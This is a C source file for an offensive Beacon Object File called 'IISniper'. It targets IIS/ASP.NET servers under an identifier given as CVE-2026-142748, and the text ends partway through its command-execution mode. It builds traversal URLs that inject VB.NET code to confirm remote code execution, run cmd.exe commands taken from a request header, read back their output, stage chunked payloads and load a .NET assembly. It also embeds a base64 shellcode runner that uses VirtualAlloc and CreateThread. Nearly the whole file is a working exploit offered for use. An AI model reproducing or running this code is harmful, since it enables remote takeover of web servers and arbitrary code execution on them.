#include <windows.h>
#include "beacon.h"

DECLSPEC_IMPORT int    WINAPI WS2_32$WSAStartup(WORD, LPWSADATA);
DECLSPEC_IMPORT int    WINAPI WS2_32$WSACleanup(void);
DECLSPEC_IMPORT SOCKET WINAPI WS2_32$socket(int, int, int);
DECLSPEC_IMPORT int    WINAPI WS2_32$connect(SOCKET, const struct sockaddr*, int);
DECLSPEC_IMPORT int    WINAPI WS2_32$send(SOCKET, const char*, int, int);
DECLSPEC_IMPORT int    WINAPI WS2_32$recv(SOCKET, char*, int, int);
DECLSPEC_IMPORT int    WINAPI WS2_32$closesocket(SOCKET);
DECLSPEC_IMPORT int    WINAPI WS2_32$shutdown(SOCKET, int);
DECLSPEC_IMPORT unsigned short WINAPI WS2_32$htons(unsigned short);
DECLSPEC_IMPORT unsigned long  WINAPI WS2_32$inet_addr(const char*);
DECLSPEC_IMPORT struct hostent* WINAPI WS2_32$gethostbyname(const char*);

DECLSPEC_IMPORT HANDLE WINAPI KERNEL32$GetProcessHeap(void);
DECLSPEC_IMPORT LPVOID WINAPI KERNEL32$HeapAlloc(HANDLE, DWORD, SIZE_T);
DECLSPEC_IMPORT BOOL   WINAPI KERNEL32$HeapFree(HANDLE, DWORD, LPVOID);
DECLSPEC_IMPORT void   WINAPI KERNEL32$Sleep(DWORD);
DECLSPEC_IMPORT DWORD  WINAPI KERNEL32$GetTickCount(void);
DECLSPEC_IMPORT int    __cdecl MSVCRT$_snprintf(char*, size_t, const char*, ...);
DECLSPEC_IMPORT int    __cdecl MSVCRT$strlen(const char*);
DECLSPEC_IMPORT void*  __cdecl MSVCRT$memset(void*, int, size_t);
DECLSPEC_IMPORT void*  __cdecl MSVCRT$memcpy(void*, const void*, size_t);
DECLSPEC_IMPORT char*  __cdecl MSVCRT$strstr(const char*, const char*);
DECLSPEC_IMPORT int    __cdecl MSVCRT$atoi(const char*);

#define HEAP_ZERO_MEMORY 0x00000008
#define CHUNK_SIZE 15000

#define RQ "\xe2\x80\x9d"
#define LQ "\xe2\x80\x9c"
#define LS "\xe2\x80\xa8"

/* CHECK: writes POSH-RCE:<hostname> to response body */
static const char VB_CHECK[] =
    RQ ",1)" LS
    "#If P=0" LS "End Sub" LS
    "Shared Sub New" LS
    "Dim r=HttpContext.Current.Response" LS
    "r.Write(" RQ "POSH-RCE:" RQ ")" LS
    "r.Write(System.Environment.MachineName)" LS
    "r.Flush" LS "r.End" LS
    "End Sub" LS "Sub R(__ctrl)" LS
    "#Const P=1" LS "#EndIf" LS
    "'POSH";

/* CHUNK: appends X-S header value to Application key "x" (Sub New).
   Caller appends per-chunk nonce "<N>:" RQ to force recompilation per chunk. */
static const char VB_CHUNK_BASE[] =
    ":" RQ ",1)" LS
    "#If P=0" LS "End Sub" LS
    "Shared Sub New" LS
    "Dim a=HttpContext.Current.Application" LS
    "a.Lock" LS
    "a(" LQ "x" RQ ")=a(" LQ "x" RQ ") & HttpContext.Current.Request.Headers(" LQ "X-S" RQ ")" LS
    "a.UnLock" LS
    "End Sub" LS "Sub R(__ctrl)" LS
    "#Const P=1" LS "#EndIf" LS
    "':";  /* caller appends: <N>:\xe2\x80\x9d */

/* SPAWN: starts cmd.exe, X-C header has args.
   Base template — caller appends <tick>:\xe2\x80\x9d as nonce for recompilation. */
static const char VB_SPAWN_BASE[] =
    ":" RQ ",1)" LS
    "#If P=0" LS "End Sub" LS
    "Shared Sub New" LS
    "Diagnostics.Process.Start(New Diagnostics.ProcessStartInfo(" LQ "cmd" RQ ","
    "HttpContext.Current.Request.Headers(" LQ "X-C" RQ "))"
    "With{.UseShellExecute=False}).WaitForExit()" LS
    "End Sub" LS
    "Sub R(__ctrl)" LS
    "#Const P=1" LS "#EndIf" LS
    "':";  /* caller appends: <tick>:\xe2\x80\x9d */

/* READ: reads %TEMP%\o and %TEMP%\e, writes to response.
   Base template — caller appends same nonce as SPAWN. */
static const char VB_READ_BASE[] =
    ":" RQ ",1)" LS
    "#If P=0" LS "End Sub" LS
    "Shared Sub New" LS
    "Dim r=HttpContext.Current.Response" LS
    "Dim t=System.IO.Path.GetTempPath" LS
    "r.WriteFile(t & " LQ "o" RQ ")" LS
    "r.WriteFile(t & " LQ "e" RQ ")" LS
    "r.End" LS
    "End Sub" LS
    "Sub R(__ctrl)" LS
    "#Const P=1" LS "#EndIf" LS
    "':";  /* caller appends: <tick>:\xe2\x80\x9d */

/* LOAD: decodes b64 from Application key "x", loads as .NET assembly.
   Base template — caller appends <tick>:\xe2\x80\x9d so it fires on repeat runs. */
static const char VB_LOAD_BASE[] =
    ":" RQ ",1)" LS
    "#If P=0" LS "End Sub" LS
    "Shared Sub New" LS
    "Dim a=HttpContext.Current.Application" LS
    "Dim b=Convert.FromBase64String(CStr(a(" LQ "x" RQ ")))" LS
    "Reflection.Assembly.Load(b).EntryPoint.Invoke(Nothing,Nothing)" LS
    "End Sub" LS
    "Sub R(__ctrl)" LS
    "#Const P=1" LS "#EndIf" LS
    "':";  /* caller appends: <tick>:\xe2\x80\x9d */

/* CHUNK_SC: same as CHUNK but writes to Application key "s" for shellcode.
   Caller appends per-chunk nonce "<N>:" RQ. */
static const char VB_CHUNK_SC_BASE[] =
    ":" RQ ",1)" LS
    "#If P=0" LS "End Sub" LS
    "Shared Sub New" LS
    "Dim a=HttpContext.Current.Application" LS
    "a.Lock" LS
    "a(" LQ "s" RQ ")=a(" LQ "s" RQ ") & HttpContext.Current.Request.Headers(" LQ "X-S" RQ ")" LS
    "a.UnLock" LS
    "End Sub" LS "Sub R(__ctrl)" LS
    "#Const P=1" LS "#EndIf" LS
    "':";  /* caller appends: <N>:\xe2\x80\x9d */

/* Embedded shellcode runner (.NET assembly, reads sc from Application["s"]) */
static const char SC_RUNNER_B64[] =
    "TVqQAAMAAAAEAAAA//8AALgAAAAAAAAAQAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    "AAAAgAAAAA4fug4AtAnNIbgBTM0hVGhpcyBwcm9ncmFtIGNhbm5vdCBiZSBydW4gaW4gRE9TIG1v"
    "ZGUuDQ0KJAAAAAAAAABQRQAATAEDAAAAAAAAAAAAAAAAAOAAAgELAQgAAAYAAAAGAAAAAAAALiUA"
    "AAAgAAAAQAAAAABAAAAgAAAAAgAABAAAAAAAAAAEAAAAAAAAAACAAAAAAgAAAAAAAAMAQIUAABAA"
    "ABAAAAAAEAAAEAAAAAAAABAAAAAAAAAAAAAAAOAkAABLAAAAAEAAAOgCAAAAAAAAAAAAAAAAAAAA"
    "AAAAAGAAAAwAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    "AAAAIAAACAAAAAAAAAAAAAAACCAAAEgAAAAAAAAAAAAAAC50ZXh0AAAANAUAAAAgAAAABgAAAAIA"
    "AAAAAAAAAAAAAAAAACAAAGAucnNyYwAAAOgCAAAAQAAAAAQAAAAIAAAAAAAAAAAAAAAAAABAAABA"
    "LnJlbG9jAAAMAAAAAGAAAAACAAAADAAAAAAAAAAAAAAAAAAAQAAAQgAAAAAAAAAAAAAAAAAAAAAQ"
    "JQAAAAAAAEgAAAACAAUAzCAAAAwEAAABAAAABAAABgAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAB4CKAgAAAoqEzAGAGUAAAABAAARKAEAAApvAgAACgoGcgEA"
    "AHBvAwAACnQDAAABKAQAAAoLBnIBAABwbwUAAAp+BgAACgeOaSAAMAAAH0AoAgAABgwHFggHjmko"
    "BwAACn4GAAAKFgh+BgAAChZ+BgAACigDAAAGJioAAABCU0pCAQABAAAAAAAMAAAAdjQuMC4zMDMx"
    "OQAAAAAFAGwAAACkAQAAI34AABACAABoAQAAI1N0cmluZ3MAAAAAeAMAAAgAAAAjVVMAgAMAABAA"
    "AAAjR1VJRAAAAJADAAB8AAAAI0Jsb2IAAAAAAAAAAgAAEEcVAhQJAAAAAPoBMwAWAAABAAAACAAA"
    "AAIAAAAEAAAACgAAAAkAAAABAAAAAQAAAAEAAAACAAAAAQAAAAIAAAAAAFkBAQAAAAAABgA/AFQA"
    "BgBfAFQACgCQAJcACgCeAJcACgC+AJcACgDKANIACgD2AJcACgASATABAAAAAAEAAAAAAAEAAQAA"
    "ABAACgAAAB0AAQABAFAgAAAAAIYY/QAnAAEAAAAAAIAAkSAMACsAAQAAAAAAgACRICoAMwAFAFgg"
    "AAAAAJEAAwE9AAsAAAABACIAAAACACQAAAADACYAAAAEACgAAAABACIAAAACACQAAAADADcAAAAE"
    "ACgAAAAFAD0AAAAGACYAEQBrAAEAEQB3AAYACQCHAAsAIQCmABAACQC3ABYAKQDFABsAMQDxAB4A"
    "OQD9ACcAQQD9ACcALgBLAEkAQQAZAAABBQAMAAEAAAEHACoAAQAEgAAAAAAAAAAAAAAAAAAAAAAI"
    "AQAABAAAAAAAAAAAAAAAaABUAAAAAAAEAAAAAAAAAAAAAABxAFABAAAAAAAAAAAAPE1vZHVsZT4A"
    "UgBWaXJ0dWFsQWxsb2MAa2VybmVsMzIAYQBzAHQAcABDcmVhdGVUaHJlYWQAc3RhcnQAZgBIdHRw"
    "QXBwbGljYXRpb25TdGF0ZQBTeXN0ZW0uV2ViAEh0dHBDb250ZXh0AGdldF9DdXJyZW50AGdldF9B"
    "cHBsaWNhdGlvbgBnZXRfSXRlbQBTdHJpbmcAU3lzdGVtAENvbnZlcnQARnJvbUJhc2U2NFN0cmlu"
    "ZwBSZW1vdmUASW50UHRyAFplcm8ATWFyc2hhbABTeXN0ZW0uUnVudGltZS5JbnRlcm9wU2Vydmlj"
    "ZXMAQ29weQBPYmplY3QALmN0b3IATWFpbgBzY19ydW5uZXIAUnVudGltZUNvbXBhdGliaWxpdHlB"
    "dHRyaWJ1dGUAU3lzdGVtLlJ1bnRpbWUuQ29tcGlsZXJTZXJ2aWNlcwBtc2NvcmxpYgBzY19ydW5u"
    "ZXIuZXhlAAAAA3MAAAAAAHl4NC0HXQdPsWVitxoRHOcABAAAEgkEIAASBQQgARwOBQABHQUOBCAB"
    "AQ4CBhgIAAQBHQUIGAgDIAABBwAEGBgJCQkJAAYYGAkYGAkYAwAAAQcHAxIFHQUYHgEAAQBUAhZX"
    "cmFwTm9uRXhjZXB0aW9uVGhyb3dzAQiwP19/EdUKOgi3elxWGTTgiQAAAAAAAAAAAAAIJQAAAAAA"
    "AAAAAAAeJQAAACAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAECUAAAAAAAAAAF9Db3JFeGVNYWluAG1z"
    "Y29yZWUuZGxsAAAAAAD/JQAgQAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    "AAAAAAAAAAAAAAEAEAAAABgAAIAAAAAAAAAAAAAAAAAAAAEAAQAAADAAAIAAAAAAAAAAAAAAAAAA"
    "AAEAAAAAAEgAAABYQAAAkAIAAAAAAAAAAAAAkAI0AAAAVgBTAF8AVgBFAFIAUwBJAE8ATgBfAEkA"
    "TgBGAE8AAAAAAL0E7/4AAAEAAAAAAAAAAAAAAAAAAAAAAD8AAAAAAAAABAAAAAIAAAAAAAAAAAAA"
    "AAAAAABEAAAAAQBWAGEAcgBGAGkAbABlAEkAbgBmAG8AAAAAACQABAAAAFQAcgBhAG4AcwBsAGEA"
    "dABpAG8AbgAAAAAAfwCwBPABAAABAFMAdAByAGkAbgBnAEYAaQBsAGUASQBuAGYAbwAAAMwBAAAB"
    "ADAAMAA3AGYAMAA0AGIAMAAAABwAAgABAEMAbwBtAG0AZQBuAHQAcwAAACAAAAAkAAIAAQBDAG8A"
    "bQBwAGEAbgB5AE4AYQBtAGUAAAAAACAAAAAsAAIAAQBGAGkAbABlAEQAZQBzAGMAcgBpAHAAdABp"
    "AG8AbgAAAAAAIAAAADAACAABAEYAaQBsAGUAVgBlAHIAcwBpAG8AbgAAAAAAMAAuADAALgAwAC4A"
    "MAAAADQACgABAEkAbgB0AGUAcgBuAGEAbABOAGEAbQBlAAAAcwBjAF8AcgB1AG4AbgBlAHIAAAAo"
    "AAIAAQBMAGUAZwBhAGwAQwBvAHAAeQByAGkAZwBoAHQAAAAgAAAALAACAAEATABlAGcAYQBsAFQA"
    "cgBhAGQAZQBtAGEAcgBrAHMAAAAAACAAAABEAA4AAQBPAHIAaQBnAGkAbgBhAGwARgBpAGwAZQBu"
    "AGEAbQBlAAAAcwBjAF8AcgB1AG4AbgBlAHIALgBlAHgAZQAAACQAAgABAFAAcgBvAGQAdQBjAHQA"
    "TgBhAG0AZQAAAAAAIAAAACgAAgABAFAAcgBvAGQAdQBjAHQAVgBlAHIAcwBpAG8AbgAAACAAAAAA"
    "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAACAAAAwA"
    "AAAwNQAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=";
#define SC_RUNNER_B64_LEN 4780

static const char *WINSXS[] = {
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ee5c4",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_59161a44c108e994",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_4f2e7db4d0385808",
};
#define WINSXS_COUNT 23

static const char *FW_PATHS[] = {
    "/Windows/Microsoft.NET/Framework/v4.0.30319/ASP.NETWebAdminFiles/default.aspx",
    "/Windows/Microsoft.NET/Framework64/v4.0.30319/ASP.NETWebAdminFiles/default.aspx",
};
#define FW_COUNT 2

static char* url_encode_dinosn(HANDLE hHeap, const char *src) {
    int srclen = MSVCRT$strlen(src);
    int maxout = srclen * 3 + 1;
    char *out = (char*)KERNEL32$HeapAlloc(hHeap, 0, maxout);
    if (!out) return NULL;
    int pos = 0;
    for (int i = 0; i < srclen && pos < maxout - 4; i++) {
        unsigned char c = (unsigned char)src[i];
        if ((c>='A'&&c<='Z')||(c>='a'&&c<='z')||(c>='0'&&c<='9')||
            c=='_'||c=='.'||c=='-'||c=='~'||
            c==':'||c==','||c==')'||c=='='||c=='('||c=='\''||c=='"') {
            out[pos++] = c;
        } else {
            pos += MSVCRT$_snprintf(out+pos, maxout-pos, "%%%02X", c);
        }
    }
    out[pos] = 0;
    return out;
}

static char* build_path(HANDLE hHeap, const char *enc, int idx) {
    const char *ws = (idx < WINSXS_COUNT) ? WINSXS[idx] : NULL;
    const char *fw = (idx >= WINSXS_COUNT) ? FW_PATHS[idx - WINSXS_COUNT] : NULL;
    int encLen = MSVCRT$strlen(enc);
    int pathSz = encLen + 512;
    char *path = (char*)KERNEL32$HeapAlloc(hHeap, HEAP_ZERO_MEMORY, pathSz);
    if (!path) return NULL;
    int pos = MSVCRT$_snprintf(path, pathSz, "/(X(A))/%s", enc);
    for (int i = 0; i < 4; i++)
        pos += MSVCRT$_snprintf(path+pos, pathSz-pos, "/.../...");
    if (ws)
        pos += MSVCRT$_snprintf(path+pos, pathSz-pos, "/Windows/WinSxS/%s/default.aspx", ws);
    else
        pos += MSVCRT$_snprintf(path+pos, pathSz-pos, "%s", fw);
    path[pos++] = '/';
    for (int i = 0; i < 42 && pos < pathSz-1; i++) path[pos++] = 's';
    pos += MSVCRT$_snprintf(path+pos, pathSz-pos, "/..?");
    for (int i = 0; i < 14; i++)
        pos += MSVCRT$_snprintf(path+pos, pathSz-pos, "\\..");
    pos += MSVCRT$_snprintf(path+pos, pathSz-pos, "?x");
    path[pos] = 0;
    return path;
}

static int raw_http_get(HANDLE hHeap, const char *host, int port,
                        const char *path, const char *extraHdr,
                        char *resp, int respSz) {
    unsigned long addr = WS2_32$inet_addr(host);
    if (addr == INADDR_NONE) {
        struct hostent *he = WS2_32$gethostbyname(host);
        if (!he || !he->h_addr_list[0]) return -1;
        MSVCRT$memcpy(&addr, he->h_addr_list[0], 4);
    }
    SOCKET s = WS2_32$socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (s == INVALID_SOCKET) return -1;
    struct sockaddr_in sa;
    MSVCRT$memset(&sa, 0, sizeof(sa));
    sa.sin_family = AF_INET;
    sa.sin_port = WS2_32$htons((unsigned short)port);
    sa.sin_addr.S_un.S_addr = addr;
    if (WS2_32$connect(s, (struct sockaddr*)&sa, sizeof(sa)) == SOCKET_ERROR)
        { WS2_32$closesocket(s); return -1; }

    int pLen = MSVCRT$strlen(path), hLen = MSVCRT$strlen(host);
    int extraLen = extraHdr ? MSVCRT$strlen(extraHdr) : 0;
    int reqSz = pLen + hLen + extraLen + 512;
    char *req = (char*)KERNEL32$HeapAlloc(hHeap, 0, reqSz);
    if (!req) { WS2_32$closesocket(s); return -1; }
    int rLen;
    if (extraHdr && extraLen > 0) {
        rLen = MSVCRT$_snprintf(req, reqSz,
            "GET %s HTTP/1.1\r\nHost: %s\r\n"
            "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\r\n"
            "Accept: */*\r\n%s\r\nConnection: close\r\n\r\n", path, host, extraHdr);
    } else {
        rLen = MSVCRT$_snprintf(req, reqSz,
            "GET %s HTTP/1.1\r\nHost: %s\r\n"
            "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\r\n"
            "Accept: */*\r\nConnection: close\r\n\r\n", path, host);
    }
    int sent = 0;
    while (sent < rLen) { int n = WS2_32$send(s, req+sent, rLen-sent, 0); if(n<=0) break; sent+=n; }
    KERNEL32$HeapFree(hHeap, 0, req);
    if (sent < rLen) { WS2_32$closesocket(s); return -1; }

    int totalRecv = 0;
    while (totalRecv < respSz - 1) {
        int n = WS2_32$recv(s, resp+totalRecv, respSz-1-totalRecv, 0);
        if (n <= 0) break;
        totalRecv += n;
    }
    resp[totalRecv] = 0;
    WS2_32$shutdown(s, 2);
    WS2_32$closesocket(s);

    int status = 0;
    if (totalRecv > 12 && resp[0]=='H'&&resp[1]=='T'&&resp[2]=='T'&&resp[3]=='P') {
        char *sp = resp + 8; while (*sp==' ') sp++;
        status = MSVCRT$atoi(sp);
    }
    return status;
}

void go(char *args, int alen) {
    datap parser;
    BeaconDataParse(&parser, args, alen);
    char *target = BeaconDataExtract(&parser, NULL);
    char *sc_b64 = BeaconDataExtract(&parser, NULL);

    if (!target || !target[0]) {
        BeaconPrintf(CALLBACK_ERROR, "Usage: iisniper <url> [b64_shellcode]");
        return;
    }

    int port = 80;
    char *hs = target;
    if (hs[0]=='h'&&hs[1]=='t'&&hs[2]=='t'&&hs[3]=='p') {
        if (hs[4]=='s') { BeaconPrintf(CALLBACK_ERROR, "HTTPS not supported"); return; }
        hs += 7;
    }
    char hostBuf[256] = {0};
    int hi = 0;
    while (hs[hi] && hs[hi]!=':' && hs[hi]!='/' && hi<255) { hostBuf[hi]=hs[hi]; hi++; }
    hostBuf[hi] = 0;
    if (hs[hi]==':') { port=0; for(int j=hi+1;hs[j]>='0'&&hs[j]<='9';j++) port=port*10+(hs[j]-'0'); }

    /* Detect mode: exec: / shellcode: / dotnet: prefix, or empty=CHECK */
    int scLen = sc_b64 ? MSVCRT$strlen(sc_b64) : 0;
    HANDLE hHeap = KERNEL32$GetProcessHeap();
    int mode = 0; /* 0=CHECK, 1=EXEC, 2=SHELLCODE, 3=DOTNET */
    char *cmdStr = NULL;
    char *cleanSc = NULL;
    int cleanLen = 0;
    char *payload = NULL;

    if (scLen >= 5 && sc_b64[0]=='e'&&sc_b64[1]=='x'&&sc_b64[2]=='e'&&sc_b64[3]=='c'&&sc_b64[4]==':') {
        mode = 1;
        cmdStr = sc_b64 + 5;
    } else if (scLen >= 10 && sc_b64[0]=='s'&&sc_b64[1]=='h'&&sc_b64[2]=='e'&&sc_b64[3]=='l'&&
               sc_b64[4]=='l'&&sc_b64[5]=='c'&&sc_b64[6]=='o'&&sc_b64[7]=='d'&&sc_b64[8]=='e'&&sc_b64[9]==':') {
        mode = 2;
        payload = sc_b64 + 10;
    }

    if (mode == 2 && payload) {
        int pLen = MSVCRT$strlen(payload);
        cleanSc = (char*)KERNEL32$HeapAlloc(hHeap, 0, pLen + 1);
        if (cleanSc) {
            for (int i = 0; i < pLen; i++) {
                char c = payload[i];
                if (c!='\r'&&c!='\n'&&c!=' '&&c!='\t')
                    cleanSc[cleanLen++] = c;
            }
            cleanSc[cleanLen] = 0;
        }
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[*] IISniper CVE-2026-142748\n    Target: %s:%d", hostBuf, port);
    if (mode == 0)
        BeaconPrintf(CALLBACK_OUTPUT, "\n    Mode: CHECK\n");
    else if (mode == 1)
        BeaconPrintf(CALLBACK_OUTPUT, "\n    Mode: EXEC => %s\n", cmdStr);
    else if (mode == 2)
        BeaconPrintf(CALLBACK_OUTPUT, "\n    Mode: SHELLCODE (%d bytes b64, %d chunks + runner)\n",
            cleanLen, (cleanLen + CHUNK_SIZE - 1) / CHUNK_SIZE);

    WSADATA wsa;
    if (WS2_32$WSAStartup(MAKEWORD(2,2), &wsa) != 0) {
        BeaconPrintf(CALLBACK_ERROR, "WSAStartup failed");
        if (cleanSc) KERNEL32$HeapFree(hHeap, 0, cleanSc);
        return;
    }

    char *resp = (char*)KERNEL32$HeapAlloc(hHeap, 0, 16384);
    if (!resp) { WS2_32$WSACleanup(); if(cleanSc) KERNEL32$HeapFree(hHeap,0,cleanSc); return; }

    /* Step 1: Find working WinSxS path.
       CHECK mode uses VB_CHECK (prints POSH-RCE in response body).
       Other modes skip CHECK to save a compilation (numRecompilesBeforeAppRestart=15)
       and probe with the first data chunk instead (HTTP 500 = path works). */
    int foundIdx = -1;

    if (mode == 0) {
        char *encCheck = url_encode_dinosn(hHeap, VB_CHECK);
        if (!encCheck) { KERNEL32$HeapFree(hHeap,0,resp); WS2_32$WSACleanup(); return; }
        for (int i = 0; i < WINSXS_COUNT + FW_COUNT; i++) {
            char *path = build_path(hHeap, encCheck, i);
            if (!path) continue;
            BeaconPrintf(CALLBACK_OUTPUT, "\n    [%d/%d] trying...", i+1, WINSXS_COUNT+FW_COUNT);
            MSVCRT$memset(resp, 0, 16384);
            int status = raw_http_get(hHeap, hostBuf, port, path, NULL, resp, 16384);
            KERNEL32$HeapFree(hHeap, 0, path);

            char *body = MSVCRT$strstr(resp, "\r\n\r\n");
            if (body && MSVCRT$strstr(body, "POSH-RCE:")) {
                char *nm = MSVCRT$strstr(body, "POSH-RCE:");
                char snip[80]; int bl = 0;
                while (nm[bl] && nm[bl]!='<' && nm[bl]!='\r' && nm[bl]!='\n' && bl<79) bl++;
                MSVCRT$memcpy(snip, nm, bl); snip[bl] = 0;
                BeaconPrintf(CALLBACK_OUTPUT, "\n[+] VULNERABLE! %s (path %d)", snip, i+1);
                foundIdx = i;
                break;
            }
            if (status > 0) BeaconPrintf(CALLBACK_OUTPUT, "    HTTP %d", status);
            else BeaconPrintf(CALLBACK_OUTPUT, "    connect failed");
        }
        KERNEL32$HeapFree(hHeap, 0, encCheck);
        if (foundIdx < 0) {
            BeaconPrintf(CALLBACK_OUTPUT, "\n[-] Not vulnerable");
            goto cleanup;
        }
        goto cleanup;
    }

    /* Non-CHECK modes: discover path using the first real data chunk.
       This avoids wasting a compilation on a separate probe. */

    /* EXEC mode: two-phase spawn + read (tick nonce for recompilation).
       Uses SPAWN as path probe — no separate CHECK needed. */
    if (mode == 1) {
        int tick = (int)KERNEL32$GetTickCount();
        int spawnBaseLen = MSVCRT$strlen(VB_SPAWN_BASE);
        char spawnVb[512];
        MSVCRT$memcpy(spawnVb, VB_SPAWN_BASE, spawnBaseLen);
        MSVCRT$_snprintf(spawnVb + spawnBaseLen, 512 - spawnBaseLen, "%d:" RQ, tick);

        char *encSpawn = url_encode_dinosn(hHeap, spawnVb);
        if (!encSpawn) { BeaconPrintf(CALLBACK_ERROR, "encode spawn failed"); goto cleanup; }

        int cmdLen = MSVCRT$strlen(cmdStr);
        int hdrSz = cmdLen + 64;
        char *xcHdr = (char*)KERNEL32$HeapAlloc(hHeap, 0, hdrSz);
        if (!xcHdr) { KERNEL32$HeapFree(hHeap, 0, encSpawn); goto cleanup; }
        MSVCRT$_snprintf(xcHdr, hdrSz, "X-C: /c %s > %%TEMP%%\\o 2>%%TEMP%%\\e", cmdStr);

        for (int i = 0; i < WINSXS_COUNT + FW_COUNT; i++) {
            char *spawnPath = build_path(hHeap, encSpawn, i);
            if (!spawnPath) continue;
            MSVCRT$memset(resp, 0, 16384);
            int s1 = raw_http_get(hHeap, hostBuf, port, spawnPath, xcHdr, resp, 16384);
            KERNEL32$HeapFree(hHeap, 0, spawnPath);
            if (s1 == 200 || s1 == 500) {
                const char *pname = (i < WINSXS_COUNT) ? WINSXS[i] : FW_PATHS[i - WINSXS_COUNT];
                BeaconPrintf(CALLBACK_OUTPUT, "\n[+] Target vulnerable (path %d)\n    %s", i+1, pname);
